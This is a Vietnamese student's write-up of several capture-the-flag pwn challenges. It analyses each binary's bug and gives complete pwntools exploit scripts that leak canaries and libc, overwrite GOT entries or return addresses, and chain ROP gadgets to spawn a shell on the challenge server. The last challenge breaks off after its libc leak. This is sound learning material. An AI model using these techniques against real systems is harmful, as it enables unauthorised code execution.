<h1 align="center">TIỆM BIMBIM CỦA HNAIW</h1>

# Đọc IDA
<img width="1327" height="677" alt="Screenshot 2026-12-21 175406" src="https://github.com/user-attachments/assets/f3e6e978-4dfc-486d-b829-166ce054942b" />

- Ở hàm main() thì chương trình sẽ chạy 1 vòng lặp vô hạn cho phép em chọn các option khác nhau
1. Nhập giá bimbim: cho phép em nhập vào biến v6 để chọn vị trí, v6 sẽ là biến index. Và nhập giá trị (dữ liệu) vào biến v5. Rồi chương trình sẽ ghi giá trị vào vị trí index của mảng table đã nhập.
2. Xem giá bimbim: chọn vị trí bằng cách nhập vào biến v4, v4 sẽ là index và chương trình sẽ in ra giá trị tại index em nhập. 
3. Ghi lời nhắn: nhập dữ liệu vào biến note 
4. Xem lời nhắn: in ra lời nhắn
5. Thoát chương trình

# Xác định Bug

<img width="648" height="608" alt="Screenshot 2026-12-21 182316" src="https://github.com/user-attachments/assets/9deb661b-ce3d-4ef2-b443-6842374cfcb9" />

- Do format nhập vào của scanf v6, v4 là `%lu` (số nguyên 8 byte không dấu) nhưng khi thực hiện so sánh thì cả 2 biến đều bị ép kiểu lại còn `int` (số nguyên 4 byte có dấu). Nên nếu em nhập vào 1 số cực lớn với `%lu` và vượt kích thước của `int`, số đó khi qua so sánh dạng `int` sẽ bị ép ngược về số âm, và em có thể truy cập được ngược lên các giá trị phía trên (Chương trình chỉ giới hạn số dương index<=31 chứ không giới hạn số âm).    
_**-> Interger Overflow + Out of bounds**_

<img width="970" height="503" alt="Screenshot 2026-12-21 183449" src="https://github.com/user-attachments/assets/4f8c185d-9374-4e19-b6d2-4807907df411" />

- Em có chạy và nhập thử thì thấy rằng không cần nhập 1 số cực lớn để khi ép kiểu bị ép về số âm. Việc nhập số âm ngay từ đầu vào scanf với format %lu thì số đó sẽ bị ép sang 1 số dương rất lớn, sau đó khi so sánh thì lại bị ép về đúng số âm em đã nhập.

# Lớp bảo vệ
<img width="926" height="230" alt="Screenshot 2026-12-21 184545" src="https://github.com/user-attachments/assets/699d1117-ede3-4be9-95aa-bdeee2f29e3f" />

- Với Patrial RELRO thì em nghĩ có thể đi theo hướng ghi đè GOT.

# Khai thác
<img width="937" height="875" alt="Screenshot 2026-12-21 184531" src="https://github.com/user-attachments/assets/2a2188bc-0e7b-41c1-9fb5-ed8090e01c6b" />

- Vì có thể truy cập index âm nên em đã kiểm tra phía trên của mảng table và ngay trên đó chính là bảng GOT. Vậy nhờ vào option 2 mà em có thể in ra được địa chỉ libc và option 1 để ghi đè GOT của 1 hàm nào đó.

<img width="202" height="62" alt="Screenshot 2026-12-21 185127" src="https://github.com/user-attachments/assets/91aeb936-379f-4767-815c-dfe8c977f574" />

- Đọc kĩ thì em thấy chỉ có option 4 là sử dụng hàm puts, với tham số là biến note. Vậy em có thể ghi vào biến note chuỗi `/bin/sh\0` rồi ghi đè đè GOT hàm puts thành hàm system, sau đó chọn option 4 để thực thi system. 

### Leak libc và tính libc base
```py
p.sendlineafter(b'lua chon> ',b'2')
p.sendlineafter(b'vi tri: ',b'-15')

p.recvuntil(b'gia tri: ')

libc_leak = int(p.recvline()[:-1],16)
print(hex(libc_leak))
libc.address = libc_leak - 0x60100
```
<img width="512" height="83" alt="Screenshot 2026-12-21 200507" src="https://github.com/user-attachments/assets/f62a84c8-2b57-4c21-b891-6745df90c91f" />

- Em đếm và truy cập ngược lên và in ra được địa chỉ libc của hàm printf, rồi từ đó tính được offset libc base

### Ghi /bin/sh vào biến note
```py
p.sendlineafter(b'lua chon> ',b'3')
p.sendlineafter(b'loi nhan: ',b'/bin/sh\0')
```
<img width="790" height="100" alt="Screenshot 2026-12-21 205314" src="https://github.com/user-attachments/assets/e5f50b1a-d539-4e1d-bc8a-768a2012c72b" />

### Ghi đè GOT hàm puts và thực thi system
```py
p.sendlineafter(b'lua chon> ',b'1')
p.sendlineafter(b'vi tri: ', b'-16')
print(hex(libc.sym['system']))
p.sendlineafter(b'gia tri: ', hex(libc.sym['system']).encode())

p.sendlineafter(b'lua chon> ',b'4')
```
<img width="938" height="268" alt="Screenshot 2026-12-21 205305" src="https://github.com/user-attachments/assets/21e36850-329b-4d7e-85da-a43111245980" />

- Do đến lúc đầu khi ghi đè GOT hàm puts em gửi `p64(libc.sym[system])` nhưng lại gặp lỗi. Lúc đó em đổi sang cách in ra địa chỉ system, rồi copy và nhập từ bàn phím vào, sau đó chọn option 4 và tạo shell.
- Lúc sau em mới nhớ ra `%lx` nhận vào ký tự hex, còn nếu dùng p64 thì nó sẽ tạo ra byte thô.
- Ví dụ: p64(0xdeadbeef) thì nó sẽ tạo ra các byte `\xef\xbe\xad\xde\x00\x00\x00\x00`, mặc dù nhìn vào nó là byte dạng hex nhưng khi truyền vào stdin là số nguyên. Do đó mà scanf với `%lx` không nhận mà trả về giá trị 0.

<img width="955" height="480" alt="Screenshot 2026-12-21 202626" src="https://github.com/user-attachments/assets/47630930-7e7f-4b29-a02b-a99a8b04d2b7" />

- Em nhập vào p64 của địa chỉ system và đúng là scanf đã trả về 0 

# Note những thứ em học được 
- Bài học em rút ra là khi khai thác hàm nào thì em cần phải đọc kĩ và hiểu hàm đó trong code. Như khi em nhập địa chỉ system vào, lẽ ra em phải đọc kĩ và hiểu format `%lx` của hàm scanf, em mất thời gian khá lâu để suy nghĩ cách đưa địa chỉ system vào.
# Script 
```py
#!/usr/bin/env python3

from pwn import *

exe = ELF("./chall_patched",checksec=False)
libc = ELF("./libc.so.6",checksec=False)
ld = ELF("./ld-linux-x86-64.so.2",checksec=False)

context.binary = exe



if args.LOCAL:
    p = process([exe.path])
    if args.GDB:
        gdb.attach(p,gdbscript='''
            b*main+60
            c
            ''')
else:
    p = remote("62.171.183.36", 30017)

p.sendlineafter(b'lua chon> ',b'2')
p.sendlineafter(b'vi tri: ',b'-15')

p.recvuntil(b'gia tri: ')

libc_leak = int(p.recvline()[:-1],16)
print(hex(libc_leak))
libc.address = libc_leak - 0x60100

p.sendlineafter(b'lua chon> ',b'3')
p.sendlineafter(b'loi nhan: ',b'/bin/sh\0')


p.sendlineafter(b'lua chon> ',b'1')
p.sendlineafter(b'vi tri: ', b'-16')
print(hex(libc.sym['system']))
p.sendlineafter(b'gia tri: ', hex(libc.sym['system']).encode())

p.sendlineafter(b'lua chon> ',b'4')


p.interactive()
```





<h1 align="center">A gift for AT23</h1>

# Phân tích code
<img width="640" height="112" alt="image" src="https://github.com/user-attachments/assets/2be1dbc7-b3cf-40dd-8a34-f37d1ca04d79" />

- Hàm main() sẽ gọi hàm gift()
<img width="638" height="467" alt="Screenshot 2026-12-20 222905" src="https://github.com/user-attachments/assets/bb1158b0-b81c-4834-b361-ececbf6d9116" />


- Khi vào hàm gift() thì ngay lập tức em thấy rõ ngay lỗi Buffer Overflow. Em kiểm tra thì không thấy trong file binary không có hàm nào để lấy shell hay in ra flag.
- Vì chỉ có 2 lần read nên lần đầu tiên em sẽ dùng để leak canary, lần thứ 2 sẽ dùng để ghi đè saved-rip

# Lớp bảo vệ
<img width="1060" height="217" alt="Screenshot 2026-12-20 234257" src="https://github.com/user-attachments/assets/71442bd4-1a1d-40d0-bb79-643a19e118a9" />

- Do là PIE bật nên em định là khi leak canary sẽ leak luôn cả saved-rip của hàm gift() để lấy địa chỉ binary. Rồi ở lần read thứ 2 em sẽ return về hàm main() để chạy lại hàm gift() tiếp tục exploit.
- Lần thứ 2 em sẽ leak địa chỉ libc sau đó lấy gadget cần thiết và nhảy vào hàm system()


# Khai thác
### Leak Canary
- buf có kích thước là 24 byte vầ bên dưới là canary
- Do byte đầu của canary luôn là null byte nên em ghi tràn lố 1 byte để leak các byte còn lại
```py
payload = b'A'*25
p.sendafter(b'> ',payload)
p.recvuntil(b'A'*25)

canary = u64(b'\x00' + p.recv(7))
saved_rbp = u64(p.recv(6)+b'\x00\x00')
log.info("CANARY: " + hex(canary))
log.info("LEAK SAVED RBP: " + hex(saved_rbp))
main = saved_rbp + 0x28
```
<img width="1477" height="416" alt="Screenshot 2026-12-21 011228" src="https://github.com/user-attachments/assets/58b3684f-0c80-4dc6-9f82-9edbf0c75d97" />

- Sau khi leak canary thì em thấy là hàm puts() nó chỉ in ra được tới 6 byte của saved-rbp. Vì lúc này không có cách leak được saved-rip để lấy địa chỉ binary nên em đã chuyển hướng sang dùng địa chỉ saved-rbp, là địa chỉ Stack mà em leak được.
- Vì có địa chỉ Stack nên em có thể tính offset đến các địa chỉ khác trên Stack, rồi em có thể ghi đè saved-rip bằng địa chỉ mình muốn. Nhưng không có địa chỉ nào mà em có thể khai thác được.
- Lúc này em thử quay lại đi theo hướng ban đầu của em là return về hàm main, không cần đến Stack. Nhưng em vẫn mất rất lâu thời gian suy nghĩ vì em nghĩ phải leak được binary thì mới quay về main mà khai thác tiếp được.
- Đến khi quan sát kỹ đặc điểm của địa chỉ binary hàm main() thì em mới tìm được cách quay về main mà không cần leak địa chỉ.

<img width="738" height="846" alt="Screenshot 2026-12-21 141809" src="https://github.com/user-attachments/assets/c674ce00-b159-4a24-95ef-7526da181006" />

- Điểm đặc biệt là dù địa chỉ binary random nhưng sau bao nhiều lần chạy thì 12 bit thấp của địa chỉ sẽ không bao giờ đổi (trong với đầu hàm main() là 2a2).

<img width="860" height="538" alt="Screenshot 2026-12-21 143045" src="https://github.com/user-attachments/assets/e4bbf680-1d8c-4b7c-92e2-1790a9b6d656" />

- Và khi so sánh địa chỉ đầu hàm main() ở địa chỉ hàm main() ở saved-rip thì em thấy chỉ khác có 1 byte đầu. Nên em chỉ cần ghi đè saved-rip 1 byte là `a2` thì sẽ nhảy luôn về được đầu hàm main.

### RETURN TO MAIN
```py
payload = b'A'*24
payload += p64(canary)
payload += p64(0)
payload += p8(0xa2)
p.sendafter(b'> ',payload)
```
- Sau khi nhảy về main thì em sẽ leak tiếp libc

### LIBC LEAK

```py
payload = b'P'*0x40
p.sendafter(b'> ',payload)
p.recvuntil(b'P'*0x40)
libc_leak = u64(p.recv(6) + b'\0\0')
print(hex(libc_leak))
libc.address = libc_leak-0x2a641
```
<img width="507" height="55" alt="Screenshot 2026-12-21 144448" src="https://github.com/user-attachments/assets/70eb4738-0846-4561-951f-53aade33a088" />

- Leak được libc thì em sẽ tính offset để có được libc base rồi tìm gadget từ libc. 

### RETURN TO SYSTEM
```py
pop_rdi = 0x000000000003d61d + libc.address
payload = b'A'*24 + p64(canary) + p64(0) + p64(pop_rdi) + p64(next(libc.search(b'/bin/sh'))) + p64(libc.sym['system'])
p.sendafter(b'> ', payload)
```
<img width="937" height="270" alt="Screenshot 2026-12-21 145448" src="https://github.com/user-attachments/assets/f92b1e71-cd65-4235-91a7-4290bb966864" />

- Do bài này flag không nằm ở thư mục hiện tại nên em cần tìm, và em thấy flag nằm ở root. 

# Script của em
```py
#!/usr/bin/env python3

from pwn import *

exe = ELF("./a_gift_for_AT23_patched",checksec=False)
libc = ELF("./libc.so.6",checksec=False)
ld = ELF("./ld-2.44.so",checksec=False)

context.binary = exe



if args.LOCAL:
    p = process([exe.path])
    if args.GDB:
        gdb.attach(p,gdbscript='''
            b*gift+89
            c
            ''')
else:
    p = remote("62.171.183.36", 30011)
### LEAK CANARY
payload = b'A'*25
p.sendafter(b'> ',payload)
p.recvuntil(b'A'*25)

canary = u64(b'\x00' + p.recv(7))
# saved_rbp = u64(p.recv(6)+b'\x00\x00')
log.info("CANARY: " + hex(canary))
# log.info("LEAK SAVED RBP: " + hex(saved_rbp))
# main = saved_rbp + 0x28

### RET TO MAIN
payload = b'A'*24
payload += p64(canary)
payload += p64(0)
payload += p8(0xa2)
p.sendafter(b'> ',payload)

### LIBC LEAK
payload = b'P'*0x40
p.sendafter(b'> ',payload)
p.recvuntil(b'P'*0x40)
libc_leak = u64(p.recv(6) + b'\0\0')
print(hex(libc_leak))
libc.address = libc_leak-0x2a641

### RET TO SYSTEM
pop_rdi = 0x000000000003d61d + libc.address
payload = b'A'*24 + p64(canary) + p64(0) + p64(pop_rdi) + p64(next(libc.search(b'/bin/sh'))) + p64(libc.sym['system'])
p.sendafter(b'> ', payload)
p.interactive()
```

## Note những điều em học được
1. Do em mất rất nhiều thời gian ở đoạn leak địa chỉ binary (mà không cần thiết đến). Em cần phải tập trung suy nghĩ vào những cái em có thể điều khiển được. Nếu đã có được hướng khai thác thì em cần chú ý những phần mà em sắp dùng đến. Ví dụ mục tiêu của em là quay về hàm main() qua saved-rip thì cần phải quan sát kỹ saved-rip và địa chỉ hàm main()
2. Từ bài này mà em cũng có tìm hiểu tại sao dù chạy bao nhiêu lần mà 12 bit cuối của hàm main() lại luôn không đổi
- Một file chương trình sẽ gồm nhiều trang nhớ khác nhau, mỗi trang nhớ có kích thước 4096 byte. Khi chạy chương trình thì các trang nhớ sẽ được sắp xếp có thể không theo thứ tự mà rải vào những vùng trống
- Hàm main() là dữ liệu nằm trong 1 trang nhớ, và 12 bit thấp đó chính là offset từ đầu trang nhớ đang chứa hàm main() đến hàm main(). Chính vì vậy dù chạy bao nhiêu lần thì 12 bit cuối đó cũng không đổi
- Lưu ý là 12 bit đó là page offset (offset của trang nhớ đó) chứ không phải offset tính từ binary base



<h1 align="center">Bổ sung chall: Free fire shop</h1>


# Xác định Bug
- Bài này đối với em code khá dài và khá khó để tìm thấy bug.




- Em đã chạy thử chương trình trước để xem thử các biến inventory và active_gun.
- Em đã equiped gun ở slot 0 và sau đó change description của khẩu súng đó, em nhập full 88 byte và kiểm tra thử:

<img width="1691" height="462" alt="Screenshot 2026-12-22 182340" src="https://github.com/user-attachments/assets/a0fc9703-11b6-49cf-b3cc-a4d2280d3042" />

- Dữ liệu em nhập vào đã ghi đè qua tên của khẩu súng ở phía dưới, tức là khẩu súng đang nằm ở slot 1. Em tiếp tục dùng lệnh tel để xem phía dưới của inventory và phát hiện ra ngay phía dưới slot cuối cùng của inventory (slot 9) là biến active_gun

<img width="1075" height="517" alt="Screenshot 2026-12-22 183608" src="https://github.com/user-attachments/assets/49bb7a73-64a2-40df-8911-ebbbbbda7daa" />

- Cụ thể hơn là phía dưới description của slot 9 là active_gun, offset từ description slot 9 tới active_gun là 80 byte, mà description cho phép nhập tận 88 byte
- Tức là em có thể ghi đè được active_gun hoặc chỉ ghi đủ 80 byte để nối tới và in ra chuỗi địa chỉ mà active_gun đang trỏ tới.


<img width="1097" height="325" alt="Screenshot 2026-12-22 185045" src="https://github.com/user-attachments/assets/2b4bf755-3c62-4a04-b952-a23e6c9d557e" />


- Em cũng phát hiện ra active_gun là con trỏ trỏ tới vị trí inventory của slot súng mà em equiped.


# Khai thác
- Trước mắt em sẽ tạm thời leak địa chỉ binary ra để tính binary base trước.

### LEAK BINARY
- Vì để thao tác với các hàm khác em cần buy và equiped gun trước.
```py
### Buy weapon
p.sendlineafter(b'> ', b'1')
p.sendlineafter(b'ID > ',b'0')
p.sendlineafter(b'Slot [0-9] > ', b'9')

### Equiped
p.sendlineafter(b'> ', b'5')
p.sendlineafter(b'Equip slot > ', b'9')

### Change description va Leak binary
p.sendlineafter(b'> ', b'4')
p.sendafter(b'Enter new inscription > ', b'A'*0x50)

p.sendlineafter(b'> ', b'4')
p.recvuntil(b'A'*0x50)
binary_leak = u64(p.recv(6) + b'\0\0')
exe.address = binary_leak - 0x47c0
log.info("BINARY LEAK: " + hex(binary_leak))
log,info("BINARY BASE: " + hex(exe.address))
p.sendafter(b'Enter new inscription > ', b'A'*0x50)

```
- Do change_desc() in ra desrciption hiện tại, nên sau khi thay đổi descriotion em gọi hàm change_desc() thêm lần nữa để nó in ra chuỗi em vừa nhập
- Có được binary rồi em sẽ tìm cách để nhảy vào hàm Meow_power() để lấy shell. 

<img width="450" height="266" alt="Screenshot 2026-12-22 190414" src="https://github.com/user-attachments/assets/6007ba29-472d-4e60-a65a-09af1c87ec5c" />



<img width="1308" height="477" alt="Screenshot 2026-12-22 212028" src="https://github.com/user-attachments/assets/836aa3eb-6c56-442d-be0b-ca67e1c4c923" />

- Quan sát hàm shoot(), em thấy khi vào hàm, chương trình sẽ nhảy vào địa chỉ active_gun+40, tức là chỗ chứa súng em đang equiped+40 byte. Theo đúng ban đầu thì nó sẽ nhảy vào hàm pam_pam().
- Em có thể ghi đè được địa chỉ mà active_gun trỏ tới, vậy nếu em ghi đè active_gun bằng địa chỉ súng equiped+8, thì lúc gọi shoot(), nó sẽ lấy địa chỉ active_gun em đã +8 vô, rồi nó cộng thêm 40 nữa -> Tức là lúc này nó sẽ trỏ tới đầu description.
- Minh họa:

<img width="818" height="327" alt="Screenshot 2026-12-22 213014" src="https://github.com/user-attachments/assets/69380f5e-d2f2-4a07-8423-ba8aeb95ef07" />

- Em đã ghi địa chỉ ban đầu mà active_gun trỏ tới cộng thêm 8 byte, và đúng là ghi gọi shoot(), cộng thêm 40 nữa là trỏ đúng tới description.
- Giờ em chỉ cần lấy địa chỉ binary ban đầu leak được cộng thêm 8 và ghi đè vào active_gun(), lúc ghi description mới thì em cũng sẽ đặt địa chỉ Meow_power() ở đầu để khi gọi shoot() thì sẽ nhảy vào và tạo shell

### Overwrite active_weapon
```py
start_descripton = binary_leak + 8
p.sendlineafter(b'> ', b'4')
p.sendafter(b'Enter new inscription > ', p64(exe.sym['Meow_power']) + b'A'*0x48 + p64(start_descripton))

p.sendlineafter(b'> ', b'6')
```

<img width="706" height="327" alt="Screenshot 2026-12-22 215400" src="https://github.com/user-attachments/assets/29315b59-8f6a-4cb8-a96c-6626c0799ecb" />

- Em chạy thử và đã thành công trỏ tới hàm Meow_power()

<img width="787" height="238" alt="Screenshot 2026-12-22 215541" src="https://github.com/user-attachments/assets/5a57212a-86d7-4930-8742-b83fabcf41ff" />

# Script của em 
```py
#!/usr/bin/env python3

from pwn import *

exe = ELF('freefire', checksec=False)

context.binary = exe



if args.LOCAL:
    p = process([exe.path])
    if args.GDB:
        gdb.attach(p,gdbscript='''
    
            b*shoot
            c
            ''')
else:
    p = remote("62.171.183.36", 30013)

### Buy weapon
p.sendlineafter(b'> ', b'1')
p.sendlineafter(b'ID > ',b'0')
p.sendlineafter(b'Slot [0-9] > ', b'9')

### Equiped
p.sendlineafter(b'> ', b'5')
p.sendlineafter(b'Equip slot > ', b'9')

### Change description va Leak binary
p.sendlineafter(b'> ', b'4')
p.sendafter(b'Enter new inscription > ', b'A'*0x50)

p.sendlineafter(b'> ', b'4')
p.recvuntil(b'A'*0x50)
binary_leak = u64(p.recv(6) + b'\0\0')
exe.address = binary_leak - 0x47c0
log.info("BINARY LEAK: " + hex(binary_leak))
log,info("BINARY BASE: " + hex(exe.address))
p.sendafter(b'Enter new inscription > ', b'A'*0x50)

### Overwrite active_weapon
start_descripton = binary_leak + 8
p.sendlineafter(b'> ', b'4')
p.sendafter(b'Enter new inscription > ', p64(exe.sym['Meow_power']) + b'A'*0x48 + p64(start_descripton))

p.sendlineafter(b'> ', b'6')


p.interactive()
```
# Note những điều em học được
- Bài này đòi hỏi em phải tập trung kỹ đọc và hiểu code, và cũng cần nhạy để phát hiện lỗi sớm hơn



<h1 align="center">Bổ sung chall: TRÀN BỘ ĐỆM - DƯƠNG TRẦN ĐĂNG NGUYỄN</h1>

# IDA
<img width="663" height="665" alt="Screenshot 2026-12-24 182738" src="https://github.com/user-attachments/assets/a4218464-f5a1-4dca-a3bf-f02e46379785" />

- Chương trình chạy 1 vòng lặp vô hạn cho phép em chọn 5 option
1. Register candidate: gọi hàm register_candidate(), nhập name, id và track
2. Import review batch: gọi hàm import_review() và buộc phải nhập đủ 0x200 byte, rồi lưu vào biến review_record
3. View application summary: gọi hàm show_summary() in ra các thông tin của candidate
4. Submit application: gọi hàm submit_application() cho phép nhập vào 0x80 byte và lưu vào biến note
5. Exit

# Xác định Bug

<img width="807" height="576" alt="Screenshot 2026-12-24 183639" src="https://github.com/user-attachments/assets/3eae94aa-6670-4c49-8af2-b5c35a35627b" />

- Sau khi xem lần lượt các hàm thì đến hàm submit_application() thì em thấy ngay lỗi buffer overflow tràn ra 64 byte ở biến note. Mà biến note là biến cục bộ nên overflow sẽ diễn ra trên Stack -> Em có thể ghi đè saved-rip của hàm submit_application()
- Nhưng file binary không có sẵn hàm system cũng không có hàm khác để tạo shell hay in flag nên em sẽ lấy ra file libc trước

<img width="1335" height="126" alt="Screenshot 2026-12-24 184452" src="https://github.com/user-attachments/assets/bd4120eb-0d45-4d7f-8b7c-b49fe84ce582" />



# Lớp bảo vệ
<img width="787" height="223" alt="Screenshot 2026-12-24 184222" src="https://github.com/user-attachments/assets/db70db97-cb9b-41ba-a209-b3c3c5a9c186" />

- Canary tắt nên em có thể thoải mái ghi đè mà không cần leak canary
- PIE tắt nên em cũng có thể nhảy các hàm khác trong binary mà không cần leak địa chỉ


# Khai thác
- Vì PIE tắt nên em lập tức kiểm tra thử gadget trước
<img width="1262" height="150" alt="Screenshot 2026-12-24 185130" src="https://github.com/user-attachments/assets/a2da04bd-d12a-4fb1-8c7e-23db4d73e0e3" />


- Em chỉ tìm được pop rdi chứ không đủ các gadget còn lại để gọi execve syscall. Nhưng pop rdi đóng vai trò làm tham số thứ nhất, em có thể khai thác 1 hàm nào đó với tham số đầu tiên do em kiểm soát.

- Ý tưởng tiếp theo của em là sẽ tìm cách leak địa chỉ libc, rồi dùng pop rdi có sẵn để nhảy vào system sau khi có libc.
- Trước khi khai thác em sẽ register candidate trước để thao tác được với các hàm khác

### Register candidate
```py
### REGISTER CANDIDATE
p.sendlineafter(b'choice> ',b'1')
p.sendlineafter(b'Full name> ', b'MEOWMEOW')
p.sendlineafter(b'Student ID> ', b'WOOFWOOF')
p.sendlineafter(b'Track (1=Web, 2=Pwn, 3=Reverse, 4=Crypto)> ',b'2')
```
- Tiếp theo em sẽ tìm cách leak libc

<img width="375" height="397" alt="Screenshot 2026-12-24 185803" src="https://github.com/user-attachments/assets/4e58f499-00d4-4438-ae4b-375bdc36584b" />

- Trong binary có hàm say(), nếu em dùng pop rdi đưa vào 1 địa chỉ binary trỏ tới địa chỉ libc và return vào hàm say(), nó sẽ in ra cho em địa chỉ libc


<img width="987" height="305" alt="Screenshot 2026-12-24 190340" src="https://github.com/user-attachments/assets/ceab1d2b-0e00-49bc-aa93-3cd18fff7090" />

- Kiểm tra bảng GOT, em sẽ chọn địa chỉ GOT hàm write rồi đưa vào pop rdi, khi return vào hàm say() thì nó sẽ in ra địa chỉ libc của write cho em.
- Nhưng em cũng cần nối theo sau đó 1 địa chỉ để quay về khi kết thúc hàm say()
- Nếu mà leak libc thành công thì em chỉ cần chọn return về hàm read của submit_application() để ghi đè luôn pop rdi và system sau khi leak bằng hàm say()

### Leak libc và return về read
```py
pop_rdi=0x0000000000401186
rw_section = 0x404e08
read_submit_application = 0x4015d0
payload =  b'A'*0x50 
payload += p64(rw_section)
payload += p64(pop_rdi)
payload += p64(exe.got['write'])
payload += p64(exe.sym['say'])
payload += p64(read_submit_application)
p.sendafter(b'Submission note> ',payload)

p.recvuntil(b'Application submitted for review.')
p.recvn(1)                                               //byte enter (0xa)                                  
libc_leak = u64(p.recvn(6) + b'\x00\x00')
print(hex(libc_leak))
libc.address = libc_leak - 0x128d50
print(hex(libc.address))
```
<img width="1482" height="788" alt="Screenshot 2026-12-24 192228" src="https://github.com/user-attachments/assets/77ae09fd-2790-41be-afaa-5515e318a963" />


- Em đã thành công leak libc và return về read
- Giờ chỉ cần ghi đè saved-rip và nhảy vào system là tạo được shell

### Return về system
```py
### RETURN TO SYSTEM
payload =  b'A'*0x50 
payload += p64(rw_section)
payload += p64(pop_rdi)
payload += p64(next(libc.search(b'/bin/sh')))
payload += p64(libc.sym['system'])
p.send(payload)
```

<img width="1132" height="257" alt="Screenshot 2026-12-24 192415" src="https://github.com/user-attachments/assets/d631421b-b4b4-41ad-bb47-86ea17bba559" />


# Script của em
```py
#!/usr/bin/env python3

from pwn import *

exe = ELF('./chall', checksec=False)
libc = ELF('./libc.so.6', checksec=False)
context.binary = exe

if args.LOCAL:
    p = process([exe.path])
    if args.GDB:
        gdb.attach(p,gdbscript='''
    
            b*0x00000000004015e6
            c
            ''')
else:
    p = remote("62.171.183.36", 30019)

# offset saved-rip submit_application() = 0x50
### REGISTER CANDIDATE
p.sendlineafter(b'choice> ',b'1')
p.sendlineafter(b'Full name> ', b'MEOWMEOW')
p.sendlineafter(b'Student ID> ', b'WOOFWOOF')
p.sendlineafter(b'Track (1=Web, 2=Pwn, 3=Reverse, 4=Crypto)> ',b'2')
p.sendlineafter(b'choice> ',b'4')


### LEAK LIBC AND RETURN TO THE SECOND READ
pop_rdi=0x0000000000401186
rw_section = 0x404e08
read_submit_application = 0x4015d0
payload =  b'A'*0x50 
payload += p64(rw_section)
payload += p64(pop_rdi)
payload += p64(exe.got['write'])
payload += p64(exe.sym['say'])
payload += p64(read_submit_application)
p.sendafter(b'Submission note> ',payload)

p.recvuntil(b'Application submitted for review.')
p.recvn(1)                                          
libc_leak = u64(p.recvn(6) + b'\x00\x00')
print(hex(libc_leak))
libc.address = libc_leak - 0x128d50
print(hex(libc.address))



### RETURN TO SYSTEM
payload =  b'A'*0x50 
payload += p64(rw_section)
payload += p64(pop_rdi)
payload += p64(next(libc.search(b'/bin/sh')))
payload += p64(libc.sym['system'])
p.send(payload)

p.interactive()

```
<h1 align="center">Bổ sung chall: TIỆM HOA QUẢ NHỎ CỦA HNAIW</h1>

# IDA
<img width="590" height="825" alt="Screenshot 2026-12-26 160150" src="https://github.com/user-attachments/assets/068c66e8-675e-4524-9e7b-64f8632024c8" />

- Chương trình chạy 1 vòng lặp cho em chọn 5 option
1. Nhập tên khách hàng: nhập tên khách hàng vào biến customer_name
2. Xem bảng giá mẫu: gọi show_price() in ra giá mẫu
3. Đặt hàng: gọi place_order() cho nhập đơn hàng vào biến note
4. In hóa đơn: in ra hóa đơn mẫu
5. Thoát

# Xác định bug

<img width="507" height="452" alt="Screenshot 2026-12-26 161245" src="https://github.com/user-attachments/assets/a91a4c17-718a-49ee-9c62-a4e223fd5958" />

- Chương trình cho phép nhập 0x200 byte vào biến note có kích thước 64 byte. Biến note là biến cục bộ nên overflow diễn ra trên Stack -> em có thể kiểm soát được saved-rip
- Nhưng hàm place_order chỉ cho phép read 1 lần, mà trong file binary cũng không có sẵn hàm tạo shell hay đọc flag. Nên em cần phải tìm cách leak libc và dùng ROPchain return về system mà chỉ với 1 lần read
# Lớp bảo vệ
<img width="995" height="246" alt="Screenshot 2026-12-26 161553" src="https://github.com/user-attachments/assets/64aac9e2-acb9-4ac6-a165-31e2ea054f7e" />

- PIE tắt nên em có thể di chuyển vào các hàm của binary mà không cần leak binary address

# Khai thác
- Em mất khá lâu để tìm cách in ra địa chỉ libc nhưng vẫn không tìm được cách in ra bằng các hàm khác, hiện tại chỉ có hàm place_order là bị buffer overflow.
- Do không tìm được cách trên mã C nên em chuyển sang mã assembly để đọc

<img width="1100" height="658" alt="Screenshot 2026-12-26 163038" src="https://github.com/user-attachments/assets/e2ac90fe-cd6a-4328-a0b5-ccf20e84f063" />

- Đọc từ hàm main() trở đi thì em thấy có 1 chỗ có thể khai thác được. Đoạn `mov rsi, rax`, rsi đóng vai trò là con trỏ trỏ tới chỗ cần in ra của printf, còn rdi là format, mà format là `%s`.
- Tức là em cần rsi chứa 1 địa chỉ đang trỏ tới địa chỉ libc -> địa chỉ GOT

<img width="992" height="217" alt="Screenshot 2026-12-26 164841" src="https://github.com/user-attachments/assets/1a1be99e-64cb-485d-84b1-a963930bbafc" />

- Em sẽ lấy địa chỉ GOT hàm puts
- Nhưng trước hết em cần tìm cách kiểm soát được rax

<img width="1482" height="130" alt="Screenshot 2026-12-26 164232" src="https://github.com/user-attachments/assets/a4833833-6229-477c-93ed-bca5c5572137" />

- Em tìm thấy gadget `mov rax, [rbp]`, nó sẽ đọc dữ liệu con của rbp, tức rbp đang chứa 1 địa chỉ thì nó sẽ đọc dữ liệu của địa chỉ đó và đưa vào rax, chứ không phải đưa chính địa chỉ mà rbp đang giữ vào rax
- Vậy nếu em để rbp giữ thẳng địa chỉ GOT của puts thì khi `mov rax, [rbp]`, rax sẽ giữ địa chỉ libc của puts. Mà khi `mov rsi, rax`, rsi sẽ giữ địa chỉ libc, rồi khi printf, nó sẽ in ra cái mà địa chỉ libc trỏ tới chứ không phải địa chỉ libc em cần.
- MINH HOẠ

<img width="1745" height="501" alt="Screenshot 2026-12-26 170218" src="https://github.com/user-attachments/assets/d8c23d72-d2a4-4d40-9f00-4833fc7b9afa" />

- Thế nên em cần rbp giữ 1 địa chỉ trung gian khác, địa chỉ trung gian sẽ giữ địa chỉ GOT.
- Mà địa chỉ trung gian có cần là 1 địa chỉ có thể nhập vào. Ban đầu chương trình cho phép nhập customer_name nên em sẽ nhập địa chỉ GOT vào customer_name, rồi rbp sẽ giữ địa chỉ của customer_name

### LEAK LIBC
```py
ret = 0x40101a
mov_rax_rbp = 0x0000000000401180
got_puts = 0x404fc0
mov_rsi_rax = 0x4012dd
customer_name = 0x405060
### CUSTOMER NAME = GOT
p.sendlineafter(b'lua chon> ',b'1')
p.sendlineafter(b'Ten khach hang> ',p64(got_puts))

### LEAK LIBC
p.sendlineafter(b'lua chon> ',b'3')
payload = b'A'*0x40
payload += p64(customer_name)                //rbp
payload += p64(mov_rax_rbp)                //đưa puts GOT vào rax
payload += p64(ret)                        //thêm 1 lệnh để địa chỉ rsp chia hết cho 16
payload += p64(mov_rsi_rax)
p.sendafter(b'Ghi chu don hang> ', payload)

p.recvuntil(b'Da dat hang. Cam on quy khach.\n')
libc_leak = u64(p.recvn(6) + b'\0\0')
log.info("LIBC LEAK: " + hex(libc_leak))
libc.address = libc_leak - 0x87cc0

```

